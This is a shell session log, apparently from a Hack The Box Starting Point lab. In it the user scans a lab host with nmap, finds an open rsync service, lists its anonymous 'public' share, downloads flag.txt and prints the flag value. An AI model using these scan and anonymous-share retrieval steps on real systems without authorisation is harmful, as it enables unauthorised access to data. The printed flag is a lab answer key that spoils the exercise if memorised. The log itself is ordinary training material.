┌─[eu-starting-point-1-dhcp]─[10.10.14.144]─[senoshibe@htb-jyhsih7c7c]─[~]
└──╼ [★]$ nmap -p- --min-rate=1000 -sV 10.129.228.37
Starting Nmap 7.95 ( https://nmap.org ) at 2026-09-08 07:51 EDT
Nmap scan report for 10.129.228.37
Host is up (0.28s latency).
Not shown: 65534 closed tcp ports (conn-refused)
PORT    STATE SERVICE VERSION
873/tcp open  rsync   (protocol version 31)

Service detection performed. Please report any incorrect results at https://nmap.org/submit/ .
Nmap done: 1 IP address (1 host up) scanned in 79.59 seconds
┌─[eu-starting-point-1-dhcp]─[10.10.14.144]─[senoshibe@htb-jyhsih7c7c]─[~]
└──╼ [★]$ rsync --list-only 10.129.228.37::
public         	Anonymous Share
┌─[eu-starting-point-1-dhcp]─[10.10.14.144]─[senoshibe@htb-jyhsih7c7c]─[~]
└──╼ [★]$ rsync --list-only 10.129.228.37::public
drwxr-xr-x          4,096 2022/10/24 18:02:23 .
-rw-r--r--             33 2022/10/24 17:32:03 flag.txt
┌─[eu-starting-point-1-dhcp]─[10.10.14.144]─[senoshibe@htb-jyhsih7c7c]─[~]
└──╼ [★]$ rsync 10.129.228.37::public/flag.txt flag.txt
┌─[eu-starting-point-1-dhcp]─[10.10.14.144]─[senoshibe@htb-jyhsih7c7c]─[~]
└──╼ [★]$ ls
cacert.der  Documents  flag.txt  my_data   Templates
Desktop     Downloads  Music     Pictures  Videos
┌─[eu-starting-point-1-dhcp]─[10.10.14.144]─[senoshibe@htb-jyhsih7c7c]─[~]
└──╼ [★]$ cat flag.txt 
72eaf5344ebb84908ae543a719830519
┌─[eu-starting-point-1-dhcp]─[10.10.14.144]─[senoshibe@htb-jyhsih7c7c]─[~]
└──╼ [★]$ 
